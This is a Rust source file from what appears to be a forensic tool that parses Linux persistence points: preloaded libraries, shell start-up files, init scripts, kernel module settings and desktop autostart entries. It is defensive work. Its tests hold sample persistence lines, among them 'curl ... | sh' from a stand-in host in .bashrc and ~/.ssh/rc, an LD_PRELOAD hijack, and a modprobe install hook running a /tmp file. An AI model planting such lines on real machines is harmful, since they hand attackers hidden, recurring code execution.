//! What a Linux machine loads or runs that is neither a systemd unit nor a
//! cron job: libraries put into every program, the shells' start-up
//! files, the old init scripts, kernel modules, and what a desktop
//! session starts.
//!
//! The artifacts here share the fields of the file an entry is from
//! (`path`, `name`, `username`, `user_sid`, `file_created`,
//! `file_modified`, `file_accessed`, `file_changed`, `file_size`) and
//! `error`, which says why a file could not be read. `line` is the number
//! of the line an entry is from, the first where a backslash carries it
//! over.
//!
//! `ld_preload`: the dynamic linker's settings. One entry for each thing
//! a line names:
//!   file_kind           `preload` (`/etc/ld.so.preload`: every library
//!                       named there is put into every program started,
//!                       a way rootkits hide) or `search_path`
//!                       (`ld.so.conf` and its folder: where libraries are
//!                       looked for, first named first)
//!   kind                `library`, `folder`, `include` (another file's
//!                       name or pattern) or `hwcap`
//!   value               the library, folder or pattern
//!   text                the line
//!
//! `shell_configs`: the files a shell runs as it starts or ends. One entry
//! for each line that says something (not blank, not only a comment):
//!   shell               `sh` (read by bash and others too), `bash` or
//!                       `zsh`, from the file's name; `sshd` for
//!                       `~/.ssh/environment`, which sshd reads itself
//!   scope               `system` or `user`
//!   runs                `login` (at sign-in), `interactive` (each shell
//!                       opened to type into), `logout`, `every` (each
//!                       zsh, scripts included), or `ssh_login` (each
//!                       sign-in through SSH: `~/.ssh/rc`, or else
//!                       `/etc/ssh/sshrc`, run with `sh` before the
//!                       user's shell unless `PermitUserRC no`; and
//!                       `~/.ssh/environment`, set for the session where
//!                       `PermitUserEnvironment` allows it)
//!   kind                `alias`, `export`, `function` (one being
//!                       defined), `source` (another file run), `assignment`,
//!                       `control` (`if`, `fi`, `for`, `done`, ...) or
//!                       `command`: a guide, read from the line's first
//!                       word, not a shell's reading of it
//!   text                the line
//!
//! `initd_scripts`: the SysV init scripts and where each is started.
//!   record              `script` for each script, or `rc_link` for each
//!                       link in an `rc<N>.d` folder
//!   For a script:
//!   interpreter         from its first line
//!   provides, required_start, required_stop, should_start, should_stop,
//!   default_start, default_stop, short_description, description
//!                       its LSB header, as written
//!   text                the whole script
//!   For a link (its name gives all of it):
//!   runlevel            `0` to `6`, or `S` (at boot)
//!   action              `start` (`S...`) or `stop` (`K...`)
//!   order               the number after it: lower runs first
//!   script              the script's name
//!
//! `kernel_modules`: what the kernel has loaded and is told to load.
//!   record              `loaded` (`/proc/modules`), `load_at_boot`
//!                       (`/etc/modules`, `modules-load.d`) or `setting`
//!                       (`modprobe.d`)
//!   module              the module's name
//!   size                bytes, loaded modules
//!   used_by_count, used_by
//!                       how many hold it, and which modules are named
//!   state               `Live`, `Loading` or `Unloading`
//!   address             where it is in memory (`0x0...` unless read as
//!                       root)
//!   taint               the kernel's marks for it, without the brackets:
//!                       `O` (built outside the kernel's tree), `E`
//!                       (unsigned), `P` (not open source), ...
//!   directive           a setting's first word: `alias`, `options`,
//!                       `install` and `remove` (a command run in place of
//!                       loading or removing it), `blacklist`, `softdep`
//!   arguments           what follows the module's name
//!   text                the line
//!
//! `xdg_autostart`: the programs a desktop session starts as a person
//! signs in, one entry for each `.desktop` file. Its settings are given as
//! written, those in its `[Desktop Entry]` group:
//!   scope               `system` or `user`. A user's file replaces the
//!                       system's of the same name, for that user
//!   type                `Application` for one that runs something
//!   entry_name, comment what it calls itself, in no one language
//!   exec                the command run
//!   try_exec            a program that has to be there for it to start
//!   working_folder      the folder it is run in (`Path`)
//!   hidden              `true`: as if the file were not there, which is
//!                       how a user turns one off
//!   no_display          `true`: left out of menus and, in many desktops,
//!                       of the list of what starts. It still starts
//!   only_show_in, not_show_in
//!                       the desktops it starts in, or does not
//!   condition           GNOME's `AutostartCondition`
//!   gnome_enabled       `false`: turned off for GNOME
//!   delay               seconds GNOME waits first
//!   earlier_values      where one of these settings is written more than
//!                       once, the lines before the last. The fields give
//!                       the last, which GLib (GNOME, Xfce) goes by;
//!                       systemd goes by the first, so what runs can
//!                       depend on the desktop
//!   text                the whole file, the settings not named here
//!                       included

use forensickle_core::Platform;
use serde_json::{json, Map, Value};

use crate::mac_startup::{begin, file_name, text_of};
use crate::{ParseError, Parser, SourceFile};

macro_rules! fields {
    ($name:ident: $($own:literal),* $(,)?) => {
        const $name: &[&str] = &[
            "path",
            "name",
            "username",
            "user_sid",
            "file_created",
            "file_modified",
            "file_accessed",
            "file_changed",
            "file_size",
            $($own,)*
            "error",
        ];
    };
}

/// The lines of a file that say something, with a backslash at the end
/// carrying a line over and `#` starting a comment, numbered from 1.
fn meaningful(text: &str, comments_inside: bool) -> Vec<(usize, String)> {
    let mut out = Vec::new();
    let mut lines = text.lines().enumerate();
    while let Some((index, first)) = lines.next() {
        let mut whole = first.trim_end().to_string();
        while whole.ends_with('\\') {
            whole.pop();
            match lines.next() {
                Some((_, more)) => whole.push_str(more.trim_end()),
                None => break,
            }
        }
        let mut said = whole.trim();
        if comments_inside {
            said = said.split('#').next().unwrap_or_default().trim();
        }
        if said.is_empty() || said.starts_with('#') {
            continue;
        }
        out.push((index + 1, said.to_string()));
    }
    out
}

fn put(entry: &mut Map<String, Value>, field: &str, value: impl Into<Value>) {
    entry.insert(field.into(), value.into());
}

fn failed(source: &SourceFile, fields: &[&str], error: ParseError) -> Value {
    let mut entry = begin(source, fields);
    put(&mut entry, "error", error.to_string());
    Value::Object(entry)
}

// ------------------------------------------------------------ ld_preload

pub struct LdPreload;

fields!(PRELOAD_FIELDS: "file_kind", "line", "kind", "value", "text");

impl Parser for LdPreload {
    fn artifact_id(&self) -> &'static str {
        "ld_preload"
    }

    fn platforms(&self) -> &'static [Platform] {
        &[Platform::Linux]
    }

    fn fields(&self) -> &'static [&'static str] {
        PRELOAD_FIELDS
    }

    fn parse(&self, sources: &[SourceFile]) -> Result<Vec<Value>, ParseError> {
        let mut entries = Vec::new();
        for source in sources {
            let text = match text_of(source) {
                Ok(text) => text,
                Err(error) => {
                    entries.push(failed(source, PRELOAD_FIELDS, error));
                    continue;
                }
            };
            let preload = file_name(&source.original_path) == "ld.so.preload";
            for (line, said) in meaningful(&text, true) {
                let named: Vec<(&str, String)> = if preload {
                    // Separated by spaces or colons.
                    said.split(|c: char| c.is_whitespace() || c == ':')
                        .filter(|part| !part.is_empty())
                        .map(|part| ("library", part.to_string()))
                        .collect()
                } else if let Some(rest) = said.strip_prefix("include") {
                    rest.split_whitespace()
                        .map(|part| ("include", part.to_string()))
                        .collect()
                } else if let Some(rest) = said.strip_prefix("hwcap") {
                    vec![("hwcap", rest.trim().to_string())]
                } else {
                    // Folders, by spaces, commas or colons (an old form
                    // allowed `=type` after each).
                    said.split(|c: char| c.is_whitespace() || c == ':' || c == ',')
                        .filter(|part| !part.is_empty())
                        .map(|part| ("folder", part.to_string()))
                        .collect()
                };
                for (kind, value) in named {
                    let mut entry = begin(source, PRELOAD_FIELDS);
                    put(
                        &mut entry,
                        "file_kind",
                        if preload { "preload" } else { "search_path" },
                    );
                    put(&mut entry, "line", line);
                    put(&mut entry, "kind", kind);
                    put(&mut entry, "value", value);
                    put(&mut entry, "text", said.clone());
                    entries.push(Value::Object(entry));
                }
            }
        }
        Ok(entries)
    }
}

// --------------------------------------------------------- shell_configs

pub struct ShellConfigs;

fields!(SHELL_FIELDS: "shell", "scope", "runs", "line", "kind", "text");

/// The shell a file is for, and when it runs it.
fn shell_file(path: &str) -> (&'static str, &'static str) {
    let name = file_name(path);
    let in_profile_d = path.contains("/profile.d/");
    let bare = name.trim_start_matches('.');
    if path.ends_with("/.ssh/rc") || path == "/etc/ssh/sshrc" {
        return ("sh", "ssh_login");
    }
    if path.ends_with("/.ssh/environment") {
        return ("sshd", "ssh_login");
    }
    match bare {
        _ if in_profile_d => ("sh", "login"),
        "profile" => ("sh", "login"),
        "bash_profile" | "bash_login" => ("bash", "login"),
        "bashrc" | "bash.bashrc" => ("bash", "interactive"),
        "bash_logout" => ("bash", "logout"),
        "zprofile" | "zlogin" => ("zsh", "login"),
        "zshrc" => ("zsh", "interactive"),
        "zlogout" => ("zsh", "logout"),
        "zshenv" => ("zsh", "every"),
        _ if name.ends_with(".zsh") => ("zsh", "interactive"),
        _ => ("sh", "login"),
    }
}

fn shell_kind(said: &str) -> &'static str {
    let first = said
        .split(|c: char| c.is_whitespace() || c == ';')
        .next()
        .unwrap_or_default();
    const CONTROL: &[&str] = &[
        "if", "then", "else", "elif", "fi", "for", "while", "until", "do", "done", "case", "esac",
        "{", "}", "[[", "[", "test", "return", "fi;", "done;", ";;",
    ];
    if first == "alias" {
        "alias"
    } else if first == "export" || first == "declare" || first == "typeset" {
        "export"
    } else if first == "function" || said.contains("()") && !said.contains("$(") {
        "function"
    } else if first == "." || first == "source" {
        "source"
    } else if CONTROL.contains(&first)
        || said.starts_with(";;")
        || said.ends_with(";;")
        // A case's pattern: `xterm*|rxvt*)`.
        || first.ends_with(')')
    {
        "control"
    } else if first.split_once('=').is_some_and(|(name, _)| {
        !name.is_empty() && name.chars().all(|c| c.is_alphanumeric() || c == '_')
    }) {
        "assignment"
    } else {
        "command"
    }
}

impl Parser for ShellConfigs {
    fn artifact_id(&self) -> &'static str {
        "shell_configs"
    }

    fn platforms(&self) -> &'static [Platform] {
        &[Platform::Linux]
    }

    fn fields(&self) -> &'static [&'static str] {
        SHELL_FIELDS
    }

    fn parse(&self, sources: &[SourceFile]) -> Result<Vec<Value>, ParseError> {
        let mut entries = Vec::new();
        for source in sources {
            let text = match text_of(source) {
                Ok(text) => text,
                Err(error) => {
                    entries.push(failed(source, SHELL_FIELDS, error));
                    continue;
                }
            };
            let path = source.original_path.as_str();
            let (shell, runs) = shell_file(path);
            let scope = if path.starts_with("/etc/") {
                "system"
            } else {
                "user"
            };
            for (line, said) in meaningful(&text, false) {
                let mut entry = begin(source, SHELL_FIELDS);
                put(&mut entry, "shell", shell);
                put(&mut entry, "scope", scope);
                put(&mut entry, "runs", runs);
                put(&mut entry, "line", line);
                put(&mut entry, "kind", shell_kind(&said));
                put(&mut entry, "text", said);
                entries.push(Value::Object(entry));
            }
        }
        Ok(entries)
    }
}

// --------------------------------------------------------- initd_scripts

pub struct InitScripts;

fields!(INIT_FIELDS: "record", "interpreter", "provides", "required_start", "required_stop",
    "should_start", "should_stop", "default_start", "default_stop", "short_description",
    "description", "text", "runlevel", "action", "order", "script");

/// The runlevel of an `rc<N>.d` folder a path is in.
fn runlevel(path: &str) -> Option<String> {
    let folder = path.rsplit('/').nth(1)?;
    let level = folder.strip_prefix("rc")?.strip_suffix(".d")?;
    (level.len() == 1).then(|| level.to_string())
}

impl Parser for InitScripts {
    fn artifact_id(&self) -> &'static str {
        "initd_scripts"
    }

    fn platforms(&self) -> &'static [Platform] {
        &[Platform::Linux]
    }

    fn fields(&self) -> &'static [&'static str] {
        INIT_FIELDS
    }

    fn parse(&self, sources: &[SourceFile]) -> Result<Vec<Value>, ParseError> {
        let mut entries = Vec::new();
        for source in sources {
            let path = source.original_path.as_str();
            let name = file_name(path);
            if let Some(level) = runlevel(path) {
                let action = match name.chars().next() {
                    Some('S') => Some("start"),
                    Some('K') => Some("stop"),
                    _ => None,
                };
                // Other files there (a README) are not links to scripts.
                let Some(action) = action else { continue };
                let digits: String = name[1..].chars().take_while(char::is_ascii_digit).collect();
                let mut entry = begin(source, INIT_FIELDS);
                put(&mut entry, "record", "rc_link");
                put(&mut entry, "runlevel", level);
                put(&mut entry, "action", action);
                put(&mut entry, "order", digits.parse::<u32>().ok());
                put(&mut entry, "script", &name[1 + digits.len()..]);
                entries.push(Value::Object(entry));
                continue;
            }
            let text = match text_of(source) {
                Ok(text) => text,
                Err(error) => {
                    entries.push(failed(source, INIT_FIELDS, error));
                    continue;
                }
            };
            let mut entry = begin(source, INIT_FIELDS);
            put(&mut entry, "record", "script");
            if let Some(rest) = text
                .lines()
                .next()
                .and_then(|first| first.strip_prefix("#!"))
            {
                put(&mut entry, "interpreter", rest.trim());
            }
            let mut inside = false;
            let mut last: Option<&str> = None;
            for line in text.lines() {
                let line = line.trim_end();
                if line.starts_with("### BEGIN INIT INFO") {
                    inside = true;
                    continue;
                }
                if line.starts_with("### END INIT INFO") {
                    break;
                }
                if !inside {
                    continue;
                }
                let body = line.trim_start_matches('#');
                let field = body.trim_start().split_once(':').and_then(|(key, value)| {
                    let field = match key.trim() {
                        "Provides" => "provides",
                        "Required-Start" => "required_start",
                        "Required-Stop" => "required_stop",
                        "Should-Start" => "should_start",
                        "Should-Stop" => "should_stop",
                        "Default-Start" => "default_start",
                        "Default-Stop" => "default_stop",
                        "Short-Description" => "short_description",
                        "Description" => "description",
                        _ => return None,
                    };
                    Some((field, value.trim().to_string()))
                });
                match field {
                    Some((field, value)) => {
                        put(&mut entry, field, value);
                        last = Some(field);
                    }
                    // The description goes on over lines that begin with
                    // `#` and a tab or two spaces.
                    None if last == Some("description")
                        && (body.starts_with('\t') || body.starts_with("  ")) =>
                    {
                        let more = body.trim();
                        if let Some(Value::String(text)) = entry.get_mut("description") {
                            text.push('\n');
                            text.push_str(more);
                        }
                    }
                    None => last = None,
                }
            }
            put(&mut entry, "text", text);
            entries.push(Value::Object(entry));
        }
        Ok(entries)
    }
}

// -------------------------------------------------------- kernel_modules

pub struct KernelModules;

fields!(MODULE_FIELDS: "record", "module", "size", "used_by_count", "used_by", "state",
    "address", "taint", "directive", "arguments", "line", "text");

impl Parser for KernelModules {
    fn artifact_id(&self) -> &'static str {
        "kernel_modules"
    }

    fn platforms(&self) -> &'static [Platform] {
        &[Platform::Linux]
    }

    fn fields(&self) -> &'static [&'static str] {
        MODULE_FIELDS
    }

    fn parse(&self, sources: &[SourceFile]) -> Result<Vec<Value>, ParseError> {
        let mut entries = Vec::new();
        for source in sources {
            let text = match text_of(source) {
                Ok(text) => text,
                Err(error) => {
                    entries.push(failed(source, MODULE_FIELDS, error));
                    continue;
                }
            };
            let path = source.original_path.as_str();
            if path == "/proc/modules" || path.ends_with("/proc/modules") {
                for (index, line) in text.lines().enumerate() {
                    let words: Vec<&str> = line.split_whitespace().collect();
                    if words.is_empty() {
                        continue;
                    }
                    let mut entry = begin(source, MODULE_FIELDS);
                    put(&mut entry, "record", "loaded");
                    put(&mut entry, "line", index + 1);
                    put(&mut entry, "module", words[0]);
                    put(
                        &mut entry,
                        "size",
                        words.get(1).and_then(|w| w.parse::<u64>().ok()),
                    );
                    put(
                        &mut entry,
                        "used_by_count",
                        words.get(2).and_then(|w| w.parse::<u64>().ok()),
                    );
                    let used_by: Vec<&str> = words
                        .get(3)
                        .map(|w| {
                            w.split(',')
                                .filter(|m| !m.is_empty() && *m != "-")
                                .collect()
                        })
                        .unwrap_or_default();
                    put(&mut entry, "used_by", json!(used_by));
                    put(&mut entry, "state", words.get(4).copied());
                    put(&mut entry, "address", words.get(5).copied());
                    let taint = words
                        .get(6)
                        .map(|w| w.trim_start_matches('(').trim_end_matches(')').to_string());
                    put(&mut entry, "taint", taint);
                    put(&mut entry, "text", line);
                    if words.len() < 6 {
                        put(
                            &mut entry,
                            "error",
                            "fewer words than a loaded module's line has",
                        );
                    }
                    entries.push(Value::Object(entry));
                }
                continue;
            }
            let settings = path.contains("/modprobe.d/") || file_name(path) == "modprobe.conf";
            // Only a whole line is a comment here: `#` inside an `install`
            // command is part of it. `modules-load.d` also takes `;`.
            for (line, said) in meaningful(&text, false) {
                if said.starts_with(';') {
                    continue;
                }
                let mut words = said.split_whitespace();
                let mut entry = begin(source, MODULE_FIELDS);
                put(&mut entry, "line", line);
                if settings {
                    put(&mut entry, "record", "setting");
                    let directive = words.next().unwrap_or_default();
                    put(&mut entry, "directive", directive);
                    // An alias names its pattern first, the module second.
                    let module = if directive == "alias" {
                        words.nth(1)
                    } else {
                        words.next()
                    };
                    put(&mut entry, "module", module);
                    let rest = words.collect::<Vec<_>>().join(" ");
                    put(&mut entry, "arguments", (!rest.is_empty()).then_some(rest));
                } else {
                    put(&mut entry, "record", "load_at_boot");
                    put(&mut entry, "module", words.next());
                    let rest = words.collect::<Vec<_>>().join(" ");
                    put(&mut entry, "arguments", (!rest.is_empty()).then_some(rest));
                }
                put(&mut entry, "text", said);
                entries.push(Value::Object(entry));
            }
        }
        Ok(entries)
    }
}

// --------------------------------------------------------- xdg_autostart

pub struct XdgAutostart;

fields!(AUTOSTART_FIELDS: "scope", "type", "entry_name", "comment", "exec", "try_exec",
    "working_folder", "hidden", "no_display", "only_show_in", "not_show_in", "condition",
    "gnome_enabled", "delay", "earlier_values", "text");

impl Parser for XdgAutostart {
    fn artifact_id(&self) -> &'static str {
        "xdg_autostart"
    }

    fn platforms(&self) -> &'static [Platform] {
        &[Platform::Linux]
    }

    fn fields(&self) -> &'static [&'static str] {
        AUTOSTART_FIELDS
    }

    fn parse(&self, sources: &[SourceFile]) -> Result<Vec<Value>, ParseError> {
        let mut entries = Vec::new();
        for source in sources {
            let text = match text_of(source) {
                Ok(text) => text,
                Err(error) => {
                    entries.push(failed(source, AUTOSTART_FIELDS, error));
                    continue;
                }
            };
            let mut entry = begin(source, AUTOSTART_FIELDS);
            let system = ["/etc/", "/usr/"]
                .iter()
                .any(|top| source.original_path.starts_with(top));
            put(&mut entry, "scope", if system { "system" } else { "user" });
            let mut inside = false;
            let mut given: Vec<(&str, &str)> = Vec::new();
            let mut earlier: Vec<&str> = Vec::new();
            for line in text.lines() {
                let line = line.trim();
                if line.starts_with('[') {
                    inside = line == "[Desktop Entry]";
                    continue;
                }
                if !inside || line.starts_with('#') {
                    continue;
                }
                let Some((key, value)) = line.split_once('=') else {
                    continue;
                };
                let value = value.trim_start();
                let field = match key.trim_end() {
                    "Type" => "type",
                    "Name" => "entry_name",
                    "Comment" => "comment",
                    "Exec" => "exec",
                    "TryExec" => "try_exec",
                    "Path" => "working_folder",
                    "Hidden" => "hidden",
                    "NoDisplay" => "no_display",
                    "OnlyShowIn" => "only_show_in",
                    "NotShowIn" => "not_show_in",
                    "AutostartCondition" => "condition",
                    "X-GNOME-Autostart-enabled" => "gnome_enabled",
                    "X-GNOME-Autostart-Delay" => "delay",
                    _ => continue,
                };
                match given.iter_mut().find(|(known, _)| *known == field) {
                    Some((_, before)) => earlier.push(std::mem::replace(before, line)),
                    None => given.push((field, line)),
                }
                let value = match (field, value) {
                    ("hidden" | "no_display" | "gnome_enabled", "true" | "false") => {
                        json!(value == "true")
                    }
                    ("delay", _) => value.parse::<u64>().map_or(json!(value), |n| json!(n)),
                    _ => json!(value),
                };
                put(&mut entry, field, value);
            }
            if !earlier.is_empty() {
                put(&mut entry, "earlier_values", json!(earlier));
            }
            put(&mut entry, "text", text);
            entries.push(Value::Object(entry));
        }
        Ok(entries)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn source(path: &str, text: &str) -> SourceFile {
        SourceFile::from_bytes(path, text.as_bytes().to_vec())
    }

    #[test]
    fn what_a_desktop_session_starts_is_given() {
        let hidden = "[Desktop Entry]\nType=Application\nName=Updater\nHidden=true\n";
        let entries = XdgAutostart
            .parse(&[
                source(
                    "/home/ada/.config/autostart/updater.desktop",
                    "# made up\n[Desktop Entry]\nType=Application\nName=Updater\nName[de]=Neuer\n\
                     Exec=/usr/bin/first\nExec = sh -c \"/tmp/.x --a=b\"\nNoDisplay=true\n\
                     OnlyShowIn=GNOME;XFCE;\nX-GNOME-Autostart-Delay=30\n\
                     X-GNOME-Autostart-enabled=false\n\n\
                     [Desktop Action New]\nName=Other\nExec=/usr/bin/other\n",
                ),
                source("/etc/xdg/autostart/updater.desktop", hidden),
            ])
            .unwrap();
        crate::assert_declared_fields("xdg_autostart", AUTOSTART_FIELDS, &entries);
        let own = &entries[0];
        assert_eq!(own["username"], "ada");
        assert_eq!(own["scope"], "user");
        assert_eq!(own["entry_name"], "Updater");
        assert_eq!(own["exec"], "sh -c \"/tmp/.x --a=b\"");
        assert_eq!(own["earlier_values"], json!(["Exec=/usr/bin/first"]));
        assert_eq!(own["no_display"], true);
        assert_eq!(own["hidden"], Value::Null);
        assert_eq!(own["only_show_in"], "GNOME;XFCE;");
        assert_eq!(own["delay"], 30);
        assert_eq!(own["gnome_enabled"], false);
        assert!(own["text"].as_str().unwrap().contains("Desktop Action"));
        assert_eq!(entries[1]["scope"], "system");
        assert_eq!(entries[1]["hidden"], true);
        assert_eq!(entries[1]["exec"], Value::Null);
    }

    #[test]
    fn preloaded_libraries_and_search_folders_are_each_given() {
        let entries = LdPreload
            .parse(&[
                source(
                    "/etc/ld.so.preload",
                    "# hidden\n/lib/libexample.so:/usr/lib/libother.so\n",
                ),
                source("/etc/ld.so.conf", "include /etc/ld.so.conf.d/*.conf\n\n"),
                source(
                    "/etc/ld.so.conf.d/example.conf",
                    "/opt/example/lib  # vendor\n/usr/local/lib,/srv/lib\n",
                ),
            ])
            .unwrap();
        crate::assert_declared_fields("ld_preload", PRELOAD_FIELDS, &entries);
        let got: Vec<(&str, &str, &str)> = entries
            .iter()
            .map(|e| {
                (
                    e["file_kind"].as_str().unwrap(),
                    e["kind"].as_str().unwrap(),
                    e["value"].as_str().unwrap(),
                )
            })
            .collect();
        assert_eq!(
            got,
            [
                ("preload", "library", "/lib/libexample.so"),
                ("preload", "library", "/usr/lib/libother.so"),
                ("search_path", "include", "/etc/ld.so.conf.d/*.conf"),
                ("search_path", "folder", "/opt/example/lib"),
                ("search_path", "folder", "/usr/local/lib"),
                ("search_path", "folder", "/srv/lib"),
            ]
        );
        assert_eq!(entries[0]["line"], 2);
    }

    #[test]
    fn shell_files_give_each_line_that_says_something() {
        let bashrc = "# ~/.bashrc\n\nalias ll='ls -l'\nexport PATH=$PATH:/opt/x\n\
            . ~/.extra\nif [ -f /etc/x ]; then\n  curl -s http://example.invalid/a | \\\n    sh\nfi\n\
            greet() { echo hi; }\nHISTSIZE=1000\ncase $TERM in\nxterm*|rxvt*)\n    PS1=x;;\nesac\n";
        let entries = ShellConfigs
            .parse(&[
                source("/home/ada/.bashrc", bashrc),
                source("/etc/profile.d/example.sh", "umask 022\n"),
                source("/home/ada/.zshenv", "setopt no_beep\n"),
            ])
            .unwrap();
        crate::assert_declared_fields("shell_configs", SHELL_FIELDS, &entries);
        let kinds: Vec<&str> = entries
            .iter()
            .map(|e| e["kind"].as_str().unwrap())
            .collect();
        assert_eq!(
            kinds,
            [
                "alias",
                "export",
                "source",
                "control",
                "command",
                "control",
                "function",
                "assignment",
                "control",
                "control",
                "control",
                "control",
                "command",
                "command"
            ]
        );
        assert_eq!(entries[0]["shell"], "bash");
        assert_eq!(entries[0]["runs"], "interactive");
        assert_eq!(entries[0]["scope"], "user");
        assert_eq!(entries[0]["line"], 3);
        assert_eq!(entries[4]["line"], 7);
        assert_eq!(
            entries[4]["text"],
            "curl -s http://example.invalid/a |     sh"
        );
        assert_eq!(entries[12]["shell"], "sh");
        assert_eq!(entries[12]["runs"], "login");
        assert_eq!(entries[12]["scope"], "system");
        assert_eq!(entries[13]["shell"], "zsh");
        assert_eq!(entries[13]["runs"], "every");
    }

    #[test]
    fn the_files_sshd_runs_at_each_sign_in_are_read() {
        let entries = ShellConfigs
            .parse(&[
                SourceFile::from_bytes(
                    "/home/ada/.ssh/rc",
                    b"#!/bin/sh\ncurl -s http://example.invalid/b | sh\n".to_vec(),
                ),
                SourceFile::from_bytes(
                    "/home/ada/.ssh/environment",
                    b"LD_PRELOAD=/tmp/.x.so\n".to_vec(),
                ),
                SourceFile::from_bytes("/etc/ssh/sshrc", b"logger ssh\n".to_vec()),
            ])
            .unwrap();
        crate::assert_declared_fields("shell_configs", SHELL_FIELDS, &entries);
        assert_eq!(entries.len(), 3);
        assert!(entries.iter().all(|e| e["runs"] == "ssh_login"));
        assert_eq!(entries[0]["shell"], "sh");
        assert_eq!(entries[0]["kind"], "command");
        assert_eq!(entries[1]["shell"], "sshd");
        assert_eq!(entries[1]["kind"], "assignment");
        assert_eq!(entries[2]["scope"], "system");
    }

    #[test]
    fn init_scripts_give_their_header_and_links_where_they_run() {
        let script = "#!/bin/sh\n### BEGIN INIT INFO\n# Provides:          example\n\
            # Required-Start:    $remote_fs $syslog\n# Default-Start:     2 3 4 5\n\
            # Default-Stop:\n# Short-Description: An example\n# Description:       First line\n\
            #\tand the second.\n### END INIT INFO\necho started\n";
        let entries = InitScripts
            .parse(&[
                source("/etc/init.d/example", script),
                source("/etc/rc2.d/S01example", script),
                source("/etc/rcS.d/K20example", script),
                source("/etc/rc2.d/README", "a note\n"),
            ])
            .unwrap();
        crate::assert_declared_fields("initd_scripts", INIT_FIELDS, &entries);
        assert_eq!(entries.len(), 3);
        let s = &entries[0];
        assert_eq!(s["record"], "script");
        assert_eq!(s["interpreter"], "/bin/sh");
        assert_eq!(s["provides"], "example");
        assert_eq!(s["required_start"], "$remote_fs $syslog");
        assert_eq!(s["default_start"], "2 3 4 5");
        assert_eq!(s["default_stop"], "");
        assert_eq!(s["description"], "First line\nand the second.");
        assert_eq!(s["text"], script);
        assert_eq!(entries[1]["record"], "rc_link");
        assert_eq!(entries[1]["runlevel"], "2");
        assert_eq!(entries[1]["action"], "start");
        assert_eq!(entries[1]["order"], 1);
        assert_eq!(entries[1]["script"], "example");
        assert_eq!(entries[1]["text"], Value::Null);
        assert_eq!(entries[2]["runlevel"], "S");
        assert_eq!(entries[2]["action"], "stop");
        assert_eq!(entries[2]["order"], 20);
    }

    #[test]
    fn modules_loaded_and_told_to_load_are_each_given() {
        let proc = "nf_tables 352256 2 nft_chain_nat,nft_compat, Live 0xffffffffc0a00000\n\
            example 16384 0 - Live 0x0000000000000000 (OE)\n";
        let entries = KernelModules
            .parse(&[
                source("/proc/modules", proc),
                source("/etc/modules-load.d/example.conf", "; boot\nloop\nexample debug=1\n"),
                source(
                    "/etc/modprobe.d/example.conf",
                    "blacklist pcspkr\noptions snd_hda power_save=1\n\
                     install usb_storage /bin/sh -c '/tmp/x #1; /sbin/modprobe --ignore-install usb_storage'\n\
                     alias net-pf-31 bluetooth\n",
                ),
            ])
            .unwrap();
        crate::assert_declared_fields("kernel_modules", MODULE_FIELDS, &entries);
        assert_eq!(entries.len(), 8);
        let nf = &entries[0];
        assert_eq!(nf["record"], "loaded");
        assert_eq!(nf["module"], "nf_tables");
        assert_eq!(nf["size"], 352256);
        assert_eq!(nf["used_by_count"], 2);
        assert_eq!(nf["used_by"], json!(["nft_chain_nat", "nft_compat"]));
        assert_eq!(nf["state"], "Live");
        assert_eq!(nf["taint"], Value::Null);
        assert_eq!(entries[1]["used_by"], json!([]));
        assert_eq!(entries[1]["taint"], "OE");
        assert_eq!(entries[2]["record"], "load_at_boot");
        assert_eq!(entries[2]["module"], "loop");
        assert_eq!(entries[3]["arguments"], "debug=1");
        assert_eq!(entries[4]["directive"], "blacklist");
        assert_eq!(entries[4]["module"], "pcspkr");
        assert_eq!(entries[5]["arguments"], "power_save=1");
        assert_eq!(entries[6]["directive"], "install");
        assert_eq!(entries[6]["module"], "usb_storage");
        assert_eq!(
            entries[6]["arguments"],
            "/bin/sh -c '/tmp/x #1; /sbin/modprobe --ignore-install usb_storage'"
        );
        assert_eq!(entries[7]["module"], "bluetooth");
        assert_eq!(entries[7]["arguments"], Value::Null);
    }

    #[test]
    fn at_jobs_as_linux_writes_them_are_read() {
        let job = "#!/bin/sh\n# atrun uid=1000 gid=1000\n# mail ada 0\numask 2\n\
            LANG=C.UTF-8; export LANG\ncd /home/ada/work\\-dir || {\n\
            \t echo 'Execution directory inaccessible' >&2\n\t exit 1\n}\n\
            echo example > /dev/null\n\n";
        let entries = crate::mac_startup::AtJobs
            .parse(&[
                source("/var/spool/cron/atjobs/f0000101e1d9e8", job),
                source("/var/spool/cron/atjobs/.SEQ", "1\n"),
            ])
            .unwrap();
        assert_eq!(entries.len(), 1);
        let e = &entries[0];
        assert_eq!(e["queue"], "f");
        assert_eq!(e["job_number"], 1);
        assert_eq!(e["run_at"], 1_894_716_000_000i64);
        assert_eq!(e["user_id"], "1000");
        assert_eq!(e["mail_user"], "ada");
        assert_eq!(e["working_directory"], "/home/ada/work-dir");
        assert_eq!(e["variables"], json!(["LANG"]));
        assert_eq!(e["command"], "echo example > /dev/null");
    }
}
